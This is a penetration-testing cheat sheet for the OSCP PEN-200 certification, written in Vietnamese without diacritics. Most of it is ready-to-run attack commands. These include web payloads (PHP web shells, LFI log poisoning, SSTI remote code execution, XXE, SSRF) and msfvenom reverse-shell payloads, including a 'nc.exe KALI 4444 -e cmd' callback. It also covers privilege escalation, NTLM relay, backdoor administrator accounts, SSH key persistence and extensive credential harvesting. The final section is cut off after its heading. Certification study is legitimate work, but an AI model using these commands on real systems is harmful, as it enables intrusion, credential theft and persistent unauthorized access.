# OSCP PEN-200 — Cheat Sheet

> **Notion Resources:**
> - [OSCP 2026 Resource](https://app.notion.com/p/OSCP-2026-Resource-38ffc7553bcc801f8c3cd93231135ebc)
> - [Flow 2026 OSCP](https://app.notion.com/p/Flow-2026-OSCP-3aefc7553bcc80b2b828d6b5d6edfd1b)
> - [PEN-200 IP/MAC 2026 — Ligolo module port forwarding](https://app.notion.com/p/PEN-200-IPMAC-2026-351fc7553bcc802dbf7fd6f62274ee99)
> - [LAB-PEN-200](https://app.notion.com/p/OSCP-LAB-2026-405fc7553bcc80e08551c8e0624855fb)

---

## HOST DISCOVERY & NMAP

```bash
# Ping sweep Linux — scan toan subnet song song, in ra IP dang UP
for i in $(seq 1 254); do (ping -c1 -W1 192.168.100.$i &>/dev/null && echo "UP: 192.168.100.$i") & done; wait

# Thay SUBNET linh hoat khi pivot sang vung khac
SUBNET=172.16.1
for i in $(seq 1 254); do (ping -c1 -W1 ${SUBNET}.$i &>/dev/null && echo "UP: ${SUBNET}.$i") & done; wait

# Ping sweep PowerShell (Windows)
1..254 | ForEach-Object { $ip="192.168.1.$_"; if(Test-Connection -Count 1 -Quiet $ip -ErrorAction SilentlyContinue){ Write-Host "UP: $ip" } }

# nmap ping sweep
nmap -sn 192.168.100.0/24 --open

# fping — rat nhanh
fping -a -g 192.168.100.0/24 2>/dev/null

# Scan qua proxychains — dung -sT (TCP connect) vi SOCKS khong ho tro SYN raw
proxychains nmap -sT -Pn --open -p 22,80,443,445,3389,8080 192.168.1.0/24
```

**Nmap chien luoc 3 buoc:**
```bash
# Buoc 1: quet tat ca 65535 ports — --min-rate 5000 = 5000 goi/giay
nmap -p- --min-rate 5000 -Pn IP -oN ports.txt

# Buoc 2: service scan tren cac port tim duoc
ports=$(grep "^[0-9]" ports.txt | cut -d'/' -f1 | tr '\n' ',')
nmap -sV -sC -p $ports IP -oN detail.txt   # -sV detect version, -sC chay default scripts

# Buoc 3: UDP — SNMP(161), TFTP(69), NFS(2049) hay bi bo sot
nmap -sU --top-ports 20 IP
```

**Port Knocking:**
```bash
cat /etc/knockd.conf   # doc sequence: 7000,8000,9000  va seq_timeout

knock 192.168.111.3 7000 8000 9000           # dung tool knock

nmap -Pn --max-retries 0 -p 7000 192.168.111.3   # nmap: --max-retries 0 = chi gui 1 SYN
nmap -Pn --max-retries 0 -p 8000 192.168.111.3
nmap -Pn --max-retries 0 -p 9000 192.168.111.3

for p in 7000 8000 9000; do nc -z -w1 192.168.111.3 $p; done   # bash+nc backup

nmap -Pn -p 22 192.168.111.3   # verify port da mo chua
git log -p --all | grep -i "knock\|sequence"   # tim sequence trong git history
```

---

## BANG PORT NHANH

| Port | Service | Thu ngay |
|------|---------|----------|
| 21 | FTP | anonymous login |
| 22 | SSH | thu creds tim duoc |
| 25 | SMTP | enum users |
| 53 | DNS | zone transfer |
| 80/443 | HTTP/HTTPS | gobuster, nikto |
| 139/445 | SMB | null session, enum |
| 389/636 | LDAP | enum users, attrs |
| 1433 | MSSQL | xp_cmdshell |
| 3306 | MySQL | read/write file |
| 3389 | RDP | thu creds |
| 5985/5986 | WinRM | evil-winrm |
| 6379 | Redis | RCE via SSH keys |
| 8080 | Tomcat | deploy WAR shell |
| 2049 | NFS | mount share |
| 27017 | MongoDB | no-auth dump |

---

## FTP (21) & SSH (22)

```bash
# FTP anonymous login — thu truoc tien luon
ftp IP             # Username: anonymous   Password: (enter trang)
ftp -A IP          # force anonymous mode

# Trong FTP:
binary             # QUAN TRONG: chuyen mode binary truoc khi transfer file nhi phan
get file.txt       # download 1 file
mget *             # download tat ca file trong thu muc hien tai
put shell.php      # upload file len (neu co quyen write)
ls -la             # hien file an

hydra -l admin -P rockyou.txt ftp://IP   # brute force FTP

# SSH
ssh user@IP
ssh -i id_rsa user@IP   # dung SSH key (chmod 600 id_rsa truoc!)
ssh -o StrictHostKeyChecking=no user@IP

# rbash/restricted shell escape qua SSH
ssh user@IP -t "bash --noprofile"   # bypass profile restriction
ssh user@IP -t "/bin/bash"
```

---

## WEB ATTACKS

### Enumeration
```bash
# gobuster dir — quet thu muc va extension pho bien
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,zip,old -t 40

# ffuf — linh hoat hon, ho tro filter theo size/status
ffuf -u http://IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -ac -e .php,.bak,.zip,.old,.conf -t 40

nikto -h http://IP -C all    # scan lo hong pho bien + misconfig
whatweb http://IP             # fingerprint framework/CMS/version
```

### VHOST / Subdomain Enumeration
```bash
curl -s http://IP/ | wc -c   # lay size response mac dinh de filter

ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://IP -H "Host: FUZZ.target.htb" -fs SIZE -t 40   # fuzz Host header

gobuster vhost -u http://target.htb -w subdomains-top1million-5000.txt --append-domain
echo "IP subdomain.target.htb" >> /etc/hosts
```

### Git / Backup File Exposure
```bash
# Buoc 1: Confirm .git co lo khong
curl -s http://IP/.git/HEAD
# → "ref: refs/heads/main"  → CO! Dump duoc

# Buoc 2: Dump toan bo source code
git-dumper http://IP/.git/ /tmp/git_dump/

# Buoc 3: Xem lich su commit — tim commit co message dang nghi
cd /tmp/git_dump/
git log --oneline                  # danh sach commit ngan gon
git log --all --oneline            # bao gom tat ca branch
git log --oneline --graph --all    # hien cay branch

# Buoc 4: Xem commit dang nghi — dong bat dau "-" la dong bi XOA
git show a3f9b2c
# → -DB_PASSWORD=SuperSecret2024!   dong bi xoa = CREDS!
git diff HEAD~1 HEAD   # so sanh 2 commit gan nhat

# Buoc 5: Auto-search credentials trong toan bo history
git log -p --all | grep "^-" | grep -i "pass\|key\|secret\|token\|api"
# "^-" = dong bi xoa trong diff — dev vo y xoa creds o day

# Buoc 6: Tim file bi xoa hoan toan
git log --all --diff-filter=D --summary | grep "delete"
git show COMMIT_HASH:path/to/deleted/file   # doc noi dung file da xoa

# Buoc 7: Checkout commit cu de xem state cu
git stash && git checkout a3f9b2c
ls -la && cat config/database.php
git checkout main   # quay lai sau khi xem xong

# Buoc 8: Grep source code hien tai
grep -ri "password\|secret\|key\|token" /tmp/git_dump/ | grep -v ".git"

# Backup files hay bi quen tren web server
curl -s http://IP/.env              # bien moi truong: DB_PASS, APP_KEY, AWS_SECRET
curl -s http://IP/wp-config.php.bak # WordPress config backup
curl -s http://IP/.htpasswd         # Apache basic auth credentials
curl -s http://IP/phpinfo.php       # leak duong dan, extension PHP
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,php.bak,bak,old,zip,tar.gz,conf,sql,log -t 40
```

### SQL Injection
```bash
sqlmap -u "http://IP/page?id=1" --dbs                     # liet ke databases
sqlmap -u "http://IP/page?id=1" -D dbname --tables        # liet ke tables
sqlmap -u "http://IP/page?id=1" -D dbname -T users --dump # dump bang users
sqlmap -u "http://IP/login" --data="user=admin&pass=test" --dbs   # POST form
sqlmap -r request.txt --level=5 --risk=3 --dbs             # tu Burp saved request
```

### LFI
```bash
curl "http://IP/page?file=../../../../etc/passwd"   # LFI co ban
curl "http://IP/page?file=....//....//etc/passwd"   # bypass filter dau ../

# PHP wrapper — doc source code (tra ve base64)
curl "http://IP/?page=php://filter/convert.base64-encode/resource=index.php"

# PHP data wrapper — thuc thi PHP code truc tiep
curl "http://IP/?page=data://text/plain,<?php system('id');?>"

# Log poisoning → RCE
curl "http://IP/" -H "User-Agent: <?php system(\$_GET['cmd']); ?>"   # inject PHP vao log
curl "http://IP/?file=/var/log/apache2/access.log&cmd=id"            # trigger qua LFI
```

### File Upload Bypass
```bash
mv shell.php shell.phtml      # alternative extension PHP
printf "GIF89a" > shell.php.gif && cat shell.php >> shell.php.gif   # magic bytes bypass
echo '<?php system($_GET["cmd"]); ?>' > shell.php   # web shell co ban
# Burp: doi Content-Type: image/jpeg de bypass MIME check
```

### SSTI / XXE / SSRF
```bash
# SSTI test — server co tinh toan khong?
# {{7*7}} → 49 = Jinja2/Twig
# ${7*7} → 49 = FreeMarker

# Jinja2 (Flask) RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__.os.popen('id').read()}}

# Twig (PHP) RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

python3 tplmap.py -u "http://IP/page?name=test" --os-shell   # auto-exploit SSTI

# XXE — doc file he thong qua XML injection
# Inject vao XML request body:
# <?xml version="1.0"?>
# <!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# <root>&xxe;</root>

# SSRF
# ?url=http://KALI_IP/test         test: bat bang nc -lvnp 80
# ?url=http://127.0.0.1:3306       scan port noi bo
# ?url=http://169.254.169.254/latest/meta-data/   AWS metadata
# Bypass IP filter: http://0177.0.0.1/ (octal)  http://2130706433/ (decimal)
```

---

## DATABASES

### MSSQL (1433)
```bash
impacket-mssqlclient USER:PASS@IP   # ket noi tu Kali
# SQL> enable_xp_cmdshell           → bat de chay OS command
# SQL> xp_cmdshell "whoami"
netexec mssql IP -u USER -p PASS -q "SELECT @@version"
netexec mssql IP -u USER -p PASS -x "whoami"
```

### MySQL (3306)
```bash
mysql -u root -p'' -h IP   # blank password
# SHOW DATABASES; USE dbname; SHOW TABLES; SELECT * FROM users;
# SELECT LOAD_FILE('/etc/passwd');   doc file he thong (can FILE privilege)
# SELECT '<?php system($_GET["cmd"]);?>' INTO OUTFILE '/var/www/html/shell.php';
```

### Redis (6379)
```bash
redis-cli -h IP ping && redis-cli -h IP keys '*'

# RCE qua SSH keys (can quyen ghi vao /root/.ssh/)
ssh-keygen -t rsa -f /tmp/redis_key -N ''
redis-cli -h IP config set dir /root/.ssh/
redis-cli -h IP config set dbfilename authorized_keys
redis-cli -h IP set crack "\n\n$(cat /tmp/redis_key.pub)\n\n"
redis-cli -h IP save
ssh -i /tmp/redis_key root@IP
```

### PostgreSQL (5432)
```bash
psql -U postgres -h IP
# \l → liet ke databases | \c dbname → chuyen database
# COPY (SELECT '') TO PROGRAM 'bash -c "..."';  → RCE
```

---

## NETWORK SERVICES

### SMB (445)
```bash
netexec smb IP -u '' -p '' --shares     # null session — liet ke shares
smbclient -L //IP/ -N                   # -N = no password
smbmap -H IP -u '' -p ''               # map shares + quyen

netexec smb IP -u USER -p PASS --shares
netexec smb IP -u USER -p PASS --sam           # dump SAM database
netexec smb IP -u USER -p PASS -x "whoami"    # execute command

smbclient //IP/ShareName -N              # ket noi share
smbclient //IP/Share -N -c 'recurse ON; mget *'   # download tat ca file de quy
```

### NFS (2049)
```bash
showmount -e IP             # liet ke shares NFS
mkdir /mnt/nfs && mount -t nfs IP:/share /mnt/nfs -o nolock   # mount ve Kali
ls -la /mnt/nfs
useradd -u 1001 fakeu && su fakeu   # neu share yeu cau UID cu the
```

### WinRM (5985/5986)
```bash
evil-winrm -i IP -u USER -p PASS
evil-winrm -i IP -u USER -H NTLM_HASH    # Pass-the-Hash
```

### Responder + NTLM Relay
```bash
# Buoc 1: Tim relay targets — may KHONG co SMB Signing
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt

# Buoc 2a: Chi bat hash → Responder (SMB/HTTP = On)
sudo responder -I tun0 -wrf
hashcat -m 5600 ntlmv2.txt rockyou.txt   # crack NTLMv2

# Buoc 2b: RELAY hash → tat SMB/HTTP truoc de khong conflict
sed -i 's/SMB = On/SMB = Off/' /etc/responder/Responder.conf
sed -i 's/HTTP = On/HTTP = Off/' /etc/responder/Responder.conf
# Terminal 1:
impacket-ntlmrelayx -tf relay_targets.txt -smb2support   # tu dong dump SAM
# Terminal 2:
sudo responder -I tun0
```

### Tomcat (8080)
```bash
# Default: admin:admin  tomcat:tomcat  tomcat:s3cret
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war
curl http://IP:8080/manager/text/deploy?path=/shell -u admin:admin -T shell.war
curl http://IP:8080/shell/   # trigger shell
```

---

## LINUX PRIVILEGE ESCALATION

```bash
id; sudo -l; uname -a   # thong tin co ban — sudo -l QUAN TRONG NHAT

find / -perm -4000 2>/dev/null   # SUID — file chay voi quyen owner (root)
find / -perm -2000 2>/dev/null   # SGID

crontab -l; cat /etc/crontab; ls /etc/cron.*   # cron jobs — script chay dinh ky

getcap -r / 2>/dev/null   # Capability — thuong bi bo sot!
# → python3 cap_setuid → python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Env vars cua processes — hay chua API key, DB password
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|token\|secret"

wget http://KALI/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh | tee /tmp/lpe.txt

# Sudo abuse — tra GTFObins: https://gtfobins.github.io/
sudo vim -c ':!/bin/bash'
sudo find / -exec bash -i \;
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo perl -e 'exec "/bin/bash"'
sudo awk 'BEGIN {system("/bin/bash")}'
sudo less /etc/passwd   # → !bash trong less

# Writable /etc/passwd — them user root moi
openssl passwd -1 -salt salt password123   # tao password hash
echo 'hacker:$1$salt$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker

# Cron job voi script writable — overwrite bang reverse shell
echo 'REVSHELL' > /path/to/cron/script.sh
```

**Restricted Shell Escape (rbash):**
```bash
# Dau hieu: "-rbash: command not allowed"

python3 -c 'import os; os.system("/bin/bash")'   # escape qua Python
vi                                                # → :!/bin/bash
nano                                              # → Ctrl+R → Ctrl+X → bash
ssh user@IP -t "bash --noprofile"                # escape qua SSH option

# Fix PATH sau khi escape
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

---

## WINDOWS PRIVILEGE ESCALATION

```powershell
whoami /all        # user, groups, privileges — doc ky phan Privileges!
systeminfo         # OS version, patches
wmic qfe list brief   # danh sach hotfix da cai → tim missing patches
cmdkey /list       # saved credentials — neu co the dung runas

# Tim file chua password
Get-ChildItem "C:\Users" -Recurse -Include *.txt,*.xml,*.ini 2>$null | Select-String "password"

# PowerShell history — dev hay go nham creds!
type C:\Users\USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

reg query HKLM /f password /t REG_SZ /s   # search "password" trong registry

# SeImpersonatePrivilege (IIS, SQL Server service accounts)
whoami /priv | findstr "Impersonate"
.\GodPotato.exe -cmd "nc.exe KALI 4444 -e cmd"   # Windows Server 2012+
.\PrintSpoofer.exe -i -c cmd                       # Windows 10/Server 2016+

# AlwaysInstallElevated — MSI chay voi SYSTEM
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i C:\temp\shell.msi   # /quiet /qn = khong hien UI

# DLL Hijacking — tim missing DLL qua procmon → tao DLL payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f dll -o missing.dll
```

---

## PERSISTENCE SAU KHI LEO THANG QUYEN

### Linux — Sau khi co root

```bash
# === THEM USER MOI VAO GROUP ROOT ===
useradd -m -s /bin/bash hacker          # tao user + home dir
echo "hacker:Password123!" | chpasswd   # dat password
usermod -aG sudo hacker                 # them vao group sudo (Ubuntu/Debian)
usermod -aG wheel hacker                # them vao group wheel (CentOS/RHEL)

# Tat can nhap password khi sudo (tiep tuc hoat dong sau restart)
echo "hacker ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers
# hoac
echo "hacker ALL=(ALL:ALL) ALL" >> /etc/sudoers

# === BAT SSH VA CHO PHEP SSH LOGIN ===
systemctl enable ssh && systemctl start ssh   # bat SSH daemon
systemctl enable sshd && systemctl start sshd  # ten khac tren RHEL/CentOS

# Cho phep SSH qua firewall
ufw allow 22/tcp       # Ubuntu UFW
firewall-cmd --permanent --add-service=ssh && firewall-cmd --reload   # firewalld

# Sua sshd_config neu can (default la /etc/ssh/sshd_config)
sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config     # cho root ssh
sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config
sed -i 's/#PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config
systemctl restart ssh   # apply thay doi

# === SSH KEY BACKDOOR (khong can password, kho detect hon) ===
mkdir -p /home/hacker/.ssh && chmod 700 /home/hacker/.ssh
# Them public key cua Kali vao authorized_keys
echo "ssh-rsa AAAA...KEY_CUA_KALI..." >> /home/hacker/.ssh/authorized_keys
chmod 600 /home/hacker/.ssh/authorized_keys
chown -R hacker:hacker /home/hacker/.ssh

# Them vao root luon cho chac
mkdir -p /root/.ssh
echo "ssh-rsa AAAA...KEY_CUA_KALI..." >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# Ket noi tu Kali:
ssh hacker@IP             # bang password
ssh -i id_rsa hacker@IP   # bang key (nhanh hon, tranh bi detect)
```

### Windows — Sau khi co Administrator/SYSTEM

```powershell
# === THEM USER MOI VAO GROUP ADMIN ===
net user hacker Password123! /add          # tao user local
net localgroup administrators hacker /add  # them vao Administrators
net localgroup "Remote Desktop Users" hacker /add   # cho phep RDP

# PowerShell equivalent (hien dai hon)
New-LocalUser "hacker" -Password (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -FullName "Hacker" -PasswordNeverExpires
Add-LocalGroupMember -Group "Administrators" -Member "hacker"
Add-LocalGroupMember -Group "Remote Desktop Users" -Member "hacker"

# === BAT RDP (3389) ===
# Bat RDP trong registry
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
# Bat NLA (Network Level Authentication) — tat neu muon ket noi khong can Kerberos
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v UserAuthentication /t REG_DWORD /d 0 /f
# Mo firewall
netsh advfirewall firewall add rule name="RDP" protocol=TCP dir=in localport=3389 action=allow
# Ket noi tu Kali:
xfreerdp /u:hacker /p:Password123! /v:IP /dynamic-resolution +clipboard   # full clipboard+resize
rdesktop IP -u hacker -p Password123!

# === BAT WINRM (5985) ===
Enable-PSRemoting -Force                   # bat WinRM service + listener
# Neu bao loi "network connection type must be Private":
Set-NetConnectionProfile -InterfaceAlias (Get-NetAdapter | Select -First 1).Name -NetworkCategory Private
Enable-PSRemoting -Force -SkipNetworkProfileCheck   # skip check
netsh advfirewall firewall add rule name="WinRM" protocol=TCP dir=in localport=5985 action=allow
# Ket noi tu Kali:
evil-winrm -i IP -u hacker -p Password123!

# === BAT SSH TREN WINDOWS (Windows 10/Server 2019+) ===
Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0   # cai OpenSSH Server
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'   # auto-start khi reboot
netsh advfirewall firewall add rule name="SSH" protocol=TCP dir=in localport=22 action=allow
# Ket noi tu Kali:
ssh hacker@IP

# === VERIFY NGUOI DUNG DA TEM ===
net user hacker          # kiem tra user + group membership
net localgroup administrators   # ai trong group admin
qwinsta                  # ai dang RDP session
```

---

## WINDOWS BACKDOOR (QUICK)

```powershell
net user hacker Password123! /add
net localgroup administrators hacker /add

reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall add rule name="RDP" protocol=TCP dir=in localport=3389 action=allow

Enable-PSRemoting -Force
evil-winrm -i IP -u hacker -p Password123!   # tu Kali
```

---

## TIM FILE NHAY CAM — CREDENTIALS HUNTING

### Linux

```bash
# === BASH HISTORY — dev hay go nham password vao terminal ===
cat ~/.bash_history
cat /home/*/.bash_history 2>/dev/null   # tat ca user
cat /root/.bash_history 2>/dev/null
# Tim thang nao co creds:
grep -i "pass\|ssh\|mysql\|ftp\|curl.*-u\|wget.*--user" ~/.bash_history

# === /etc/ — config he thong ===
cat /etc/passwd         # danh sach user (hash o /etc/shadow)
cat /etc/shadow         # hash password (can root)
cat /etc/mysql/my.cnf 2>/dev/null          # MySQL root password
cat /etc/mysql/debian.cnf 2>/dev/null      # MySQL debian-sys-maint user + pass
cat /etc/postgresql/*/main/pg_hba.conf 2>/dev/null  # PostgreSQL auth config
cat /etc/vsftpd.conf 2>/dev/null           # FTP: anon login, local users
cat /etc/proftpd/proftpd.conf 2>/dev/null
cat /etc/nginx/sites-enabled/* 2>/dev/null | grep -i "pass\|auth\|secret"
cat /etc/apache2/sites-enabled/* 2>/dev/null | grep -i "pass\|auth"
find /etc -name "*.conf" -o -name "*.cfg" 2>/dev/null | xargs grep -li "password" 2>/dev/null

# === /home/ — user files ===
ls -la /home/*/   # xem tat ca home dir + file an
cat /home/*/.netrc 2>/dev/null         # FTP/HTTP auto-login: machine host login USER password PASS
cat /home/*/.git-credentials 2>/dev/null   # git stored credentials (plain text!)
cat /home/*/.ssh/id_rsa 2>/dev/null    # SSH private key
find /home -name "*.txt" -o -name "*.conf" -o -name "*.ini" 2>/dev/null | \
  xargs grep -li "pass\|cred\|secret" 2>/dev/null

# === /var/www/ — web app credentials ===
# WordPress
find /var/www -name "wp-config.php" 2>/dev/null | xargs grep "DB_" 2>/dev/null
# Laravel
find /var/www -name ".env" 2>/dev/null | xargs cat 2>/dev/null
# Django
find /var/www -name "settings.py" 2>/dev/null | xargs grep -i "password\|secret\|database" 2>/dev/null
# Rails
find /var/www -name "database.yml" 2>/dev/null | xargs cat 2>/dev/null
# PHP generic
find /var/www -name "config.php" -o -name "db.php" -o -name "database.php" 2>/dev/null | \
  xargs grep -i "pass\|user\|host" 2>/dev/null

# === /opt/ — app cai them (Jenkins, Tomcat, custom app) ===
find /opt -name "*.conf" -o -name "*.xml" -o -name "*.yml" -o -name "*.properties" 2>/dev/null | \
  xargs grep -li "password\|secret\|credential" 2>/dev/null
# Tomcat users
find /opt -name "tomcat-users.xml" 2>/dev/null | xargs cat 2>/dev/null
# Jenkins
find /opt /var/lib/jenkins -name "credentials.xml" 2>/dev/null
find /opt /var/lib/jenkins -name "*.xml" 2>/dev/null | xargs grep -li "password" 2>/dev/null

# === /tmp/ — file tam thoi, dev test hay de o day ===
ls -la /tmp/ && find /tmp -type f 2>/dev/null | xargs grep -li "pass\|cred" 2>/dev/null
# Neu co database dump, backup, script test → doc ngay

# === Process env vars — credentials passed via environment ===
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|token\|secret\|api"
# Hoac xem process cu the:
ps aux | grep -i "mysql\|postgres\|redis\|app"   # tim PID
cat /proc/PID/environ | tr '\0' '\n'             # doc env vars cua process do

# === SSH keys ===
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null
find / -name "*.pem" -o -name "*.key" 2>/dev/null | grep -v "/etc/ssl"
find / -name "authorized_keys" 2>/dev/null   # xem ai SSH duoc vao may nao

# === Ansible / DevOps ===
find / -name "*.vault" -o -name "vault.yml" 2>/dev/null | xargs grep -l "ANSIBLE_VAULT" 2>/dev/null
find / -name "*.yml" -name "vars*" 2>/dev/null | xargs grep -li "password\|secret" 2>/dev/null
cat ~/.ansible/vault_password_file 2>/dev/null   # file chua vault password!

# === Docker / Container ===
cat ~/.docker/config.json 2>/dev/null   # registry credentials (base64)
find / -name "docker-compose.yml" -o -name "docker-compose.yaml" 2>/dev/null | \
  xargs grep -i "password\|secret\|token" 2>/dev/null

# === ZIMBRA (Mail Server) ===
cat /opt/zimbra/conf/localconfig.xml   # LDAP pass, MySQL pass — rat nhieu creds!
su zimbra -c "zmlocalconfig -s zimbra_ldap_password"
su zimbra -c "zmlocalconfig -s mysql_root_password"
su zimbra -c "zmlocalconfig -s ldap_root_password"
su zimbra -c "zmlocalconfig -s ldap_postfix_password"
su zimbra -c "zmprov ga admin | grep -i pass"
cat /opt/zimbra/.ssh/id_rsa 2>/dev/null

# === GITLAB ===
cat /etc/gitlab/gitlab.rb | grep -i "password\|secret\|token\|db_"
cat /etc/gitlab/gitlab-secrets.json   # otp_key_base, db_key_base
grep "password:" /var/opt/gitlab/gitlab-rails/etc/database.yml

# === CONFLUENCE / JIRA (Atlassian) ===
find /opt/atlassian -name "dbconfig.xml" 2>/dev/null | xargs cat
find /opt/atlassian -name "confluence.cfg.xml" 2>/dev/null | xargs grep "password"
find /var/atlassian -name "*.cfg.xml" 2>/dev/null | xargs grep -i "pass"

# === NAGIOS / ZABBIX (Monitoring) ===
cat /etc/zabbix/zabbix_server.conf | grep -i "DBPassword"
cat /etc/zabbix/zabbix_agentd.conf | grep -i "pass"
cat /usr/local/nagios/etc/htpasswd.users   # web UI credentials

# === ROUNDCUBE / POSTFIX / DOVECOT (Mail) ===
cat /etc/roundcubemail/config.inc.php | grep -i "pass\|db_"
cat /etc/postfix/sasl_passwd 2>/dev/null   # SMTP relay credentials PLAINTEXT!
cat /etc/dovecot/dovecot.conf | grep -i "pass"

# === WORDPRESS / JOOMLA / DRUPAL ===
find /var/www -name "wp-config.php" | xargs grep "DB_"          # WordPress
find /var/www -name "configuration.php" | xargs grep "password" # Joomla
find /var/www -name "settings.php" | xargs grep "password"      # Drupal

# === GRAFANA ===
cat /etc/grafana/grafana.ini | grep -i "password\|secret"
# grafana.db la SQLite — copy ve Kali: sqlite3 grafana.db "SELECT * FROM user"

# === OPENVPN ===
find /etc/openvpn -name "*.conf" -o -name "*.ovpn" 2>/dev/null | xargs grep -i "password"
cat /etc/openvpn/auth.txt 2>/dev/null   # plain text user:pass

# === JENKINS ===
find /var/lib/jenkins -name "credentials.xml" | xargs cat 2>/dev/null
cat /var/lib/jenkins/secrets/initialAdminPassword 2>/dev/null

# === One-liner quet het ===
grep -rli "password\|passwd\|secret\|token\|api_key\|credential" \
  /etc/ /home/ /var/www/ /opt/ /tmp/ /root/ 2>/dev/null | \
  grep -v "Binary\|\.pyc\|\.png\|\.jpg"
```

### Windows

```powershell
# === POWERSHELL HISTORY — hay co nhat! ===
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
# Tat ca user:
Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\" -ErrorAction SilentlyContinue | Get-Content

# === REGISTRY — Windows hay luu creds o day ===
# AutoLogon credentials (plaintext!)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
# → DefaultUserName, DefaultPassword, AutoAdminLogon
# Putty saved sessions
reg query "HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions" /s
# VNC password (encrypted nhung crack dc)
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\RealVNC\WinVNC4" /v password
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\TightVNC\Server" /v Password
# SNMP community string
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s | findstr "Community"
# Search toan bo registry
reg query HKLM /f "password" /t REG_SZ /s 2>nul
reg query HKCU /f "password" /t REG_SZ /s 2>nul

# === UNATTEND / SYSPREP — Windows setup files, hay co admin pass ===
type C:\Windows\Panther\Unattend.xml 2>nul
type C:\Windows\Panther\Unattended.xml 2>nul
type C:\Windows\System32\sysprep\sysprep.xml 2>nul
type C:\Windows\System32\sysprep\Unattend.xml 2>nul
type C:\unattend.xml 2>nul
# Tim: <Password><Value>BASE64</Value> → decode ra plaintext

# === IIS / WEB SERVER ===
type C:\inetpub\wwwroot\web.config 2>nul              # connection strings, app secrets
type C:\inetpub\wwwroot\appsettings.json 2>nul        # .NET app config
Get-ChildItem C:\inetpub -Recurse -Include web.config,appsettings.json 2>$null | \
  Select-String "password\|connectionString\|secret" -CaseSensitive:$false

# === XAMPP / WAMP / MAMP (dev environment) ===
type C:\xampp\mysql\bin\my.ini 2>nul          # MySQL root pass thường blank hoặc 'root'
type C:\xampp\FileZillaFTP\FileZilla Server.xml 2>nul   # FTP users + pass
type C:\xampp\apache\conf\extra\httpd-ssl.conf 2>nul
type C:\wamp\bin\mysql\mysql*\my.ini 2>nul

# === FILES NHAY CAM TRONG USER PROFILE ===
type C:\Users\*\.ssh\id_rsa 2>nul             # SSH private key
type C:\Users\*\.git-credentials 2>nul        # Git stored credentials
type C:\Users\*\.netrc 2>nul                  # FTP credentials
type C:\Users\*\AppData\Roaming\FileZilla\sitemanager.xml 2>nul   # FileZilla sites + pass
type C:\Users\*\AppData\Roaming\FileZilla\recentservers.xml 2>nul
# KeePass database
Get-ChildItem C:\Users -Recurse -Include *.kdbx,*.kdb 2>$null

# === TIM FILE CO TU KHOA NHAY CAM ===
# PowerShell (cham hon nhung day du)
Get-ChildItem "C:\Users","C:\inetpub","C:\xampp","C:\opt","C:\Program Files" `
  -Recurse -Include *.txt,*.xml,*.config,*.conf,*.ini,*.yml,*.json,*.ps1,*.bat,*.cmd `
  -ErrorAction SilentlyContinue | `
  Select-String -Pattern "password|passwd|secret|credential|api_key|token" `
  -CaseSensitive:$false | Select Path,LineNumber,Line | Format-List

# CMD (nhanh hon)
findstr /si "password" C:\Users\*.txt C:\Users\*.xml C:\Users\*.ini 2>nul
findstr /si "password" C:\inetpub\*.config C:\inetpub\*.xml 2>nul

# === SAVED CREDENTIALS (Windows Credential Manager) ===
cmdkey /list                  # xem credentials da luu
# Neu co → dung runas /savecred de leo thang
runas /user:Administrator /savecred "cmd /c whoami"

# === STICKY NOTES (Windows 10) — user hay ghi pass o day! ===
type C:\Users\*\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_*\LocalState\plum.sqlite 2>nul
# File sqlite → copy ve Kali doc bang sqlite3

# === C:\WINDOWS\TEMP va C:\TEMP ===
